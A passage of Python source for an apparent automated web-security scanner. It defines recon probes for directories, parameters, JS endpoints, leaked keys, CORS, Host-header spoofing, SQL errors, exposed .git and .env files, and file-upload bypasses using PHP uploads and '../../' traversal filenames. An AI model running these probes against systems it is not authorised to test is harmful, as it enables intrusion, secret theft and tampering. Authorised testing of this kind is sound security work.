        A("dir gobuster", "output/dirs_gobuster.txt", [("gobuster", "gobuster", ["gobuster", "dir", "-u", "{url}", "-w", "{wl:dirs}", "-t", "{threads}", "-q", "--no-error"])], post=sort_unique, timeout="crawl"),
        A("dir ext", "output/dirs_ext.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:files}", "-e", ".php,.bak,.old,.txt,.zip", "-mc", "200,301,302,403", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("dir backup", "output/dirs_backup.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/indexFUZZ", "-w", "{wl:backup}", "-mc", "200,301,302,403", "-ac", "-s"])], post=sort_unique),
        A("dir recursive", "output/dirs_recursive.txt", [("feroxbuster", "feroxbuster", ["feroxbuster", "-u", "{url}", "-w", "{wl:dirs}", "-d", "3", "-t", "{threads}", "--no-state", "-q", "-C", "404"])], post=sort_unique, timeout="crawl"),
        A("dir status", "output/dirs_status.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/FUZZ", "-w", "{wl:paths}", "-mc", "all", "-ac", "-s", "-v"])], post=dedupe, timeout="crawl"),
        A("dir dedupe", "output/dirs_unique.txt", [("sort", "sort", ["sort", "-u", "{artifacts}/dirs.json"])], post=dedupe),
        A("dir chain", "output/dirs_chain.txt", [("httpx", "httpx", ["httpx", "-silent", "-l", "{targets}", "-mc", "all", "-status-code", "-title"])], post=dedupe),
    ], discover=discover_dirs)

cap("surface.param-mine", "Parameter discovery and reflection testing", "discovery",
    [("target", True, None)],
    ["arjun", "x8", "paramspider", "ffuf", "curl"],
    [
        A("param arjun", "output/params.txt", [("arjun", "arjun", ["arjun", "-u", "{url}", "-m", "GET,POST", "-t", "20", "--stable"])], post=strip_ansi, timeout="crawl"),
        A("param x8", "output/params_x8.txt", [("x8", "x8", ["x8", "-u", "{url}", "-w", "{wl:params}", "-m", "GET"])], post=strip_ansi, timeout="crawl"),
        A("param spider", "output/params_spider.txt", [("paramspider", "paramspider", ["paramspider", "-d", "{host}", "--quiet"])], post=dedupe),
        A("param fuzz", "output/params_fuzz.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ=1", "-w", "{wl:params}", "-mc", "all", "-ac", "-fs", "0", "-s"])], post=sort_unique),
        A("param reflect", "output/params_reflect.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}/?FUZZ=84nreflect", "-w", "{wl:params}", "-mr", "84nreflect", "-s"])], post=sort_unique),
        A("param base", "output/params_base.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[?&]([a-zA-Z0-9_\-]{1,30})=", t))))),
        A("param post", "output/params_post.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-X", "POST", "-d", "FUZZ=1", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param json", "output/params_json.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"FUZZ\":1}", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param head", "output/params_head.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{url}", "-H", "FUZZ: 1", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique),
        A("param live", "output/params_live.txt", [("ffuf", "ffuf", ["ffuf", "-u", "{targets}", "-w", "{wl:params}", "-mc", "all", "-ac", "-s"])], post=sort_unique, timeout="crawl"),
        A("param verdict", "output/params_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "len=%{size_download} code=%{http_code}\n", "{url}"])]),
    ], discover=discover_params)

cap("surface.js-crawl", "JavaScript-aware crawling and endpoint harvest", "discovery",
    [("target", True, None), ("depth", False, "3")],
    ["katana", "hakrawler", "gospider"],
    [
        A("js katana", "output/crawl.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-jc", "-kf", "all", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js headless", "output/crawl_headless.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-jc", "-hl", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js hakrawler", "output/crawl_hakrawler.txt", [("hakrawler", "hakrawler", ["hakrawler", "-url", "{url}", "-depth", "{depth}", "-plain"])], post=sort_unique, timeout="crawl"),
        A("js gospider", "output/crawl_gospider.txt", [("gospider", "gospider", ["gospider", "-s", "{url}", "-d", "{depth}", "-c", "10", "--no-robots", "-q"])], post=sort_unique, timeout="crawl"),
        A("js files", "output/js_files.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-em", "js", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js forms", "output/forms.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-aff", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js scope", "output/crawl_scope.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "{depth}", "-fs", "rdn", "-silent"])], post=sort_unique, timeout="crawl"),
        A("js known", "output/crawl_known.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "2", "-fs", "rdn", "-silent", "-passive"])], post=sort_unique, timeout="crawl"),
        A("js robots", "output/crawl_robots.txt", [("katana", "katana", ["katana", "-u", "{url}", "-d", "1", "-silent", "-kf", "none"])], post=sort_unique),
        A("js unique", "output/crawl_unique.txt", [("sort", "sort", ["sort", "-u", "{artifacts}/live_targets.txt"])], post=dedupe),
        A("js verdict", "output/crawl_verdict.txt", [("wc", "wc", ["wc", "-l", "{artifacts}/live_targets.txt"])]),
    ], discover=discover_live)

cap("surface.js-extract", "Endpoint, secret and key extraction from JS", "discovery",
    [("target", True, None)],
    ["curl", "trufflehog", "gitleaks"],
    [
        A("ext endpoints", "output/ext_endpoints.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[\"'](/[A-Za-z0-9_\-./?=&]{2,80})[\"']", t))))),
        A("ext urls", "output/ext_urls.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=grep_urls),
        A("ext secrets", "output/ext_secrets.txt", [("trufflehog", "trufflehog", ["trufflehog", "filesystem", "{artifacts}", "--no-update", "--json"])], post=json_pretty, timeout="long"),
        A("ext gitleaks", "output/ext_gitleaks.txt", [("gitleaks", "gitleaks", ["gitleaks", "detect", "-s", "{artifacts}", "-v", "--no-git"])], post=strip_ansi),
        A("ext keys", "output/ext_keys.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"(AKIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", t))))),
        A("ext buckets", "output/ext_buckets.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"([a-z0-9.\-]+\.s3[.\-][a-z0-9\-]*\.amazonaws\.com|storage\.googleapis\.com/[a-z0-9._\-]+)", t))))),
        A("ext emails", "output/ext_emails.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(sorted(set(re.findall(r"[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}", t))))),
        A("ext comments", "output/ext_comments.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"TODO|FIXME|HACK|XXX|debug|password|token", l, re.I))),
        A("ext sourcemap", "output/ext_sourcemap.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}.map"])]),
        A("ext hash", "output/ext_hash.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: hashlib.sha256(t.encode()).hexdigest()),
        A("ext verdict", "output/ext_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "len=%{size_download}\n", "{url}"])]),
    ])

cap("surface.url-harvest", "Historical URL and asset harvesting", "discovery",
    [("target", True, None)],
    ["gau", "waymore", "waybackurls"],
    [
        A("hist gau", "output/hist.txt", [("gau", "gau", ["gau", "--threads", "10", "--subs", "{host}"])], post=sort_unique, timeout="crawl"),
        A("hist waymore", "output/hist_waymore.txt", [("waymore", "waymore", ["waymore", "-i", "{host}", "-mode", "U", "-oU", "{artifacts}/waymore.txt"])], timeout="crawl"),
        A("hist wayback", "output/hist_wayback.txt", [("waybackurls", "waybackurls", ["waybackurls", "{host}"])], post=sort_unique, timeout="crawl"),
        A("hist params", "output/hist_params.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if "=" in l))), timeout="crawl"),
        A("hist files", "output/hist_files.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"\.(js|json|xml|zip|bak|sql|pdf|env|config)$", l)))), timeout="crawl"),
        A("hist api", "output/hist_api.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"/api/|/v1/|/v2/|/graphql", l)))), timeout="crawl"),
        A("hist admin", "output/hist_admin.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(l for l in t.splitlines() if re.search(r"admin|manage|console|dashboard|debug", l, re.I)))), timeout="crawl"),
        A("hist hosts", "output/hist_hosts.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set(urllib.parse.urlsplit(l).hostname or "" for l in t.splitlines() if l.startswith("http")))), timeout="crawl"),
        A("hist ext", "output/hist_ext.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: "\n".join(sorted(set((l.rsplit(".", 1)[-1] if "." in l.split("?")[0] else "none") for l in t.splitlines()))), timeout="crawl"),
        A("hist count", "output/hist_count.txt", [("gau", "gau", ["gau", "{host}"])], post=lambda t: str(len([l for l in t.splitlines() if l.strip()])), timeout="crawl"),
        A("hist verdict", "output/hist_verdict.txt", [("gau", "gau", ["gau", "--threads", "5", "{host}"])], post=dedupe, timeout="crawl"),
    ])

cap("surface.robots-sitemap", "Well-known file and policy disclosure", "discovery",
    [("target", True, None)],
    ["curl"],
    [
        A("well robots", "output/robots.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/robots.txt"])]),
        A("well sitemap", "output/sitemap.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/sitemap.xml"])]),
        A("well security", "output/security.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.well-known/security.txt"])]),
        A("well humans", "output/humans.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/humans.txt"])]),
        A("well ads", "output/ads.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/ads.txt"])]),
        A("well crossdomain", "output/crossdomain.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/crossdomain.xml"])]),
        A("well clientaccess", "output/clientaccess.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/clientaccesspolicy.xml"])]),
        A("well wellknown", "output/wellknown.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.well-known/", "{url}/.well-known/openid-configuration", "{url}/.well-known/change-password"])], post=dedupe),
        A("well manifest", "output/manifest.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/manifest.json"])]),
        A("well sitemapindex", "output/sitemapindex.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/sitemap_index.xml"])]),
        A("well verdict", "output/well_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "robots=%{http_code}\n", "{url}/robots.txt"])]),
    ])

cap("surface.api-schema", "API schema, docs and console exposure", "discovery",
    [("target", True, None)],
    ["curl", "nuclei"],
    [
        A("api swagger", "output/api_swagger.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/swagger.json", "{url}/swagger/v1/swagger.json", "{url}/api/swagger.json"])], post=dedupe),
        A("api openapi", "output/api_openapi.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/openapi.json", "{url}/openapi.yaml", "{url}/api-docs"])], post=dedupe),
        A("api graphql", "output/api_graphql.txt", [("curl", "curl", ["curl", "-sk", "-X", "POST", "-H", "Content-Type: application/json", "-d", "{\"query\":\"{__schema{types{name}}}\"}", "{url}/graphql"])]),
        A("api graphiql", "output/api_graphiql.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/graphiql", "{url}/playground", "{url}/altair"])], post=dedupe),
        A("api redoc", "output/api_redoc.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/redoc", "{url}/docs", "{url}/api/docs"])], post=dedupe),
        A("api wsdl", "output/api_wsdl.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/service?wsdl", "{url}/wsdl", "{url}/?wsdl"])], post=dedupe),
        A("api raml", "output/api_raml.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/api.raml", "{url}/raml/api.raml"])], post=dedupe),
        A("api postman", "output/api_postman.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/postman.json", "{url}/collection.json"])], post=dedupe),
        A("api actuator", "output/api_actuator.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/actuator", "{url}/actuator/health", "{url}/actuator/info", "{url}/actuator/env"])], post=dedupe),
        A("api versions", "output/api_versions.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/api/v1", "{url}/api/v2", "{url}/v1", "{url}/v2"])], post=dedupe),
        A("api nuclei", "output/api_nuclei.txt", [("nuclei", "nuclei", ["nuclei", "-u", "{url}", "-tags", "swagger,graphql,exposure", "-silent", "-no-color"])], post=strip_ansi, timeout="long"),
    ])

cap("surface.cors-check", "CORS policy and origin trust testing", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("cors reflect", "output/cors_reflect.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|vary|HTTP/", l, re.I))),
        A("cors null", "output/cors_null.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: null", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors sub", "output/cors_sub.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://sub.{host}", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors creds", "output/cors_creds.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "-H", "Cookie: a=1", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control-allow-credentials|access-control-allow-origin", l, re.I))),
        A("cors preflight", "output/cors_preflight.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "-H", "Origin: https://evil.example", "-H", "Access-Control-Request-Method: PUT", "-H", "Access-Control-Request-Headers: authorization", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors wildcard", "output/cors_wildcard.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control-allow-origin:\s*\*", l, re.I))),
        A("cors vary", "output/cors_vary.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^vary:", l, re.I))),
        A("cors api", "output/cors_api.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Origin: https://evil.example", "{url}/api", "{url}/api/v1"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"access-control|HTTP/", l, re.I))),
        A("cors methods", "output/cors_methods.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"allow", l, re.I))),
        A("cors verdict", "output/cors_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "-H", "Origin: https://evil.example", "{url}"])]),
    ])

cap("surface.methods-check", "HTTP method and verb exposure", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("method options", "output/methods_options.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "OPTIONS", "{url}"])], post=dedupe),
        A("method trace", "output/methods_trace.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "TRACE", "{url}"])], post=dedupe),
        A("method put", "output/methods_put.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PUT", "-d", "84n", "{url}/84n-method.txt"])], post=dedupe),
        A("method delete", "output/methods_delete.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "DELETE", "{url}/84n-method.txt"])], post=dedupe),
        A("method patch", "output/methods_patch.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PATCH", "-d", "84n", "{url}"])], post=dedupe),
        A("method propfind", "output/methods_propfind.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "PROPFIND", "-H", "Depth: 1", "{url}"])], post=dedupe),
        A("method mkcol", "output/methods_mkcol.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "MKCOL", "{url}/84n-dir/"])], post=dedupe),
        A("method copy", "output/methods_copy.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "COPY", "-H", "Destination: {url}/84n-copy.txt", "{url}/84n-method.txt"])], post=dedupe),
        A("method move", "output/methods_move.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "MOVE", "-H", "Destination: {url}/84n-moved.txt", "{url}/84n-copy.txt"])], post=dedupe),
        A("method allow", "output/methods_allow.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^allow:", l, re.I))),
        A("method verdict", "output/methods_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code}\n", "-X", "OPTIONS", "{url}"])]),
    ])

cap("surface.host-header", "Host header and proxy header handling", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("host xfh", "output/host_xfh.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Host: evil.example", "{url}"])], post=dedupe),
        A("host xff", "output/host_xff.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-For: 127.0.0.1", "{url}"])], post=dedupe),
        A("host xorig", "output/host_xorig.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Original-URL: /admin", "{url}"])], post=dedupe),
        A("host xrewrite", "output/host_xrewrite.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Rewrite-URL: /admin", "{url}"])], post=dedupe),
        A("host forwarded", "output/host_forwarded.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Forwarded: host=evil.example;proto=http", "{url}"])], post=dedupe),
        A("host override", "output/host_override.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: evil.example", "{url}"])], post=dedupe),
        A("host absolute", "output/host_absolute.txt", [("curl", "curl", ["curl", "-sk", "-i", "--request-target", "GET {url}/ HTTP/1.1"])], post=dedupe),
        A("host duplicate", "output/host_duplicate.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}", "-H", "Host: evil.example", "{url}"])], post=dedupe),
        A("host port", "output/host_port.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "Host: {host}:1", "{url}"])], post=dedupe),
        A("host cache", "output/host_cache.txt", [("curl", "curl", ["curl", "-sk", "-i", "-H", "X-Forwarded-Server: evil.example", "{url}"])], post=dedupe),
        A("host verdict", "output/host_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{redirect_url}\n", "-H", "X-Forwarded-Host: evil.example", "{url}"])]),
    ])

cap("surface.cookie-audit", "Cookie flag and scope audit", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("cookie list", "output/cookies.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I))),
        A("cookie secure", "output/cookies_secure.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "secure" not in l.lower())),
        A("cookie httponly", "output/cookies_httponly.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "httponly" not in l.lower())),
        A("cookie samesite", "output/cookies_samesite.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I) and "samesite" not in l.lower())),
        A("cookie domain", "output/cookies_domain.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*domain=", l, re.I))),
        A("cookie path", "output/cookies_path.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*path=/", l, re.I))),
        A("cookie expiry", "output/cookies_expiry.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:.*(expires|max-age)", l, re.I))),
        A("cookie prefix", "output/cookies_prefix.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:\s*(__Host-|__Secure-)", l, re.I))),
        A("cookie login", "output/cookies_login.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "{url}/login", "{url}/admin"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"^set-cookie:", l, re.I))),
        A("cookie raw", "output/cookies_raw.txt", [("curl", "curl", ["curl", "-sk", "-D", "-", "-o", "/dev/null", "{url}"])], post=dedupe),
        A("cookie verdict", "output/cookies_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "cookies=%{num_cookies} code=%{http_code}\n", "{url}"])]),
    ])

cap("surface.error-leak", "Error, stack trace and path disclosure", "config",
    [("target", True, None)],
    ["curl"],
    [
        A("err 404", "output/err_404.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/84n-not-found"])], post=dedupe),
        A("err 500", "output/err_500.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?x=%00", "{url}/%00", "{url}/?id[]=1"])], post=dedupe),
        A("err sql", "output/err_sql.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?id=1%27", "{url}/?id=1%27%27"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"SQL|syntax|mysql|postgres|ORA-|ODBC", l, re.I))),
        A("err trace", "output/err_trace.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}/?debug=1", "{url}/?test=1"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"at [a-z]+\.[A-Za-z]+|Traceback|Exception|stack", l))),
        A("err paths", "output/err_paths.txt", [("curl", "curl", ["curl", "-sk", "{url}/84n-not-found", "{url}/?f=1"])], post=grep_paths),
        A("err version", "output/err_version.txt", [("curl", "curl", ["curl", "-sk", "-i", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"server:|x-powered-by:|x-aspnet-version:|x-generator:", l, re.I))),
        A("err source", "output/err_source.txt", [("curl", "curl", ["curl", "-sk", "{url}/index.php~", "{url}/index.php.bak", "{url}/index.php.save"])], post=dedupe),
        A("err debug", "output/err_debug.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/debug", "{url}/console", "{url}/_debug"])], post=dedupe),
        A("err headers", "output/err_headers.txt", [("curl", "curl", ["curl", "-sk", "-i", "-X", "HEAD", "{url}/84n-not-found"])], post=dedupe),
        A("err long", "output/err_long.txt", [("curl", "curl", ["curl", "-sk", "{url}/?" + "p=" + "B" * 8000])], post=dedupe),
        A("err verdict", "output/err_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "code=%{http_code} len=%{size_download}\n", "{url}/84n-not-found"])]),
    ])

cap("surface.backup-files", "Backup, VCS and config file exposure", "config",
    [("target", True, None)],
    ["curl", "git-dumper"],
    [
        A("bak git", "output/bak_git.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.git/config", "{url}/.git/HEAD", "{url}/.git/index"])], post=dedupe),
        A("bak svn", "output/bak_svn.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.svn/entries", "{url}/.svn/wc.db"])], post=dedupe),
        A("bak hg", "output/bak_hg.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/.hg/requires", "{url}/.hg/store"])], post=dedupe),
        A("bak env", "output/bak_env.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.env", "{url}/.env.local", "{url}/.env.production"])], post=dedupe),
        A("bak dsstore", "output/bak_dsstore.txt", [("curl", "curl", ["curl", "-sk", "-o", "{loot}/DS_Store", "-w", "%{http_code} %{size_download}\n", "{url}/.DS_Store"])]),
        A("bak config", "output/bak_config.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/web.config", "{url}/config.php.bak", "{url}/wp-config.php.bak", "{url}/settings.py"])], post=dedupe),
        A("bak dump", "output/bak_dump.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_download} %{url_effective}\n", "{url}/backup.sql", "{url}/dump.sql", "{url}/db.sql", "{url}/backup.zip", "{url}/backup.tar.gz"])], post=dedupe),
        A("bak editor", "output/bak_editor.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}/index.php~", "{url}/index.php.swp", "{url}/index.php.save"])], post=dedupe),
        A("bak docker", "output/bak_docker.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/Dockerfile", "{url}/docker-compose.yml"])], post=dedupe),
        A("bak ci", "output/bak_ci.txt", [("curl", "curl", ["curl", "-sk", "-w", "\n%{http_code}\n", "{url}/.gitlab-ci.yml", "{url}/.github/workflows/main.yml", "{url}/Jenkinsfile"])], post=dedupe),
        A("bak verdict", "output/bak_verdict.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "git=%{http_code}\n", "{url}/.git/config"])]),
    ])

cap("surface.upload-probe", "Upload handling and bypass testing", "config",
    [("target", True, None), ("upload_path", False, "/upload")],
    ["curl"],
    [
        A("up detect", "output/up_detect.txt", [("curl", "curl", ["curl", "-sk", "{url}"])], post=lambda t: "\n".join(l for l in t.splitlines() if re.search(r"type=\"file\"|enctype|multipart", l, re.I))),
        A("up probe", "output/up_probe.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}{upload_path}/", "{url}/uploads/", "{url}/files/"])], post=dedupe),
        A("up plain", "output/up_plain.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.txt;filename=up.txt", "{url}{upload_path}"])], post=dedupe),
        A("up php", "output/up_php.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;filename=up.php", "-F", "submit=1", "{url}{upload_path}"])], post=dedupe),
        A("up mime", "output/up_mime.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;type=image/png;filename=up.png", "{url}{upload_path}"])], post=dedupe),
        A("up double", "output/up_double.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.php;filename=up.php.jpg", "{url}{upload_path}"])], post=dedupe),
        A("up traversal", "output/up_traversal.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/up.txt;filename=../../up.txt", "{url}{upload_path}"])], post=dedupe),
        A("up polyglot", "output/up_polyglot.txt", [("curl", "curl", ["curl", "-sk", "-i", "-F", "file=@{markers}/poly.gif;filename=poly.gif.php", "{url}{upload_path}"])], post=dedupe),
        A("up verify", "output/up_verify.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{url_effective}\n", "{url}{upload_path}/up.txt", "{url}/uploads/up.txt", "{url}/up.txt"])], post=dedupe),
        A("up limits", "output/up_limits.txt", [("curl", "curl", ["curl", "-sk", "-o", "/dev/null", "-w", "%{http_code} %{size_upload}\n", "-F", "file=@{markers}/big.txt;filename=big.txt", "{url}{upload_path}"])]),
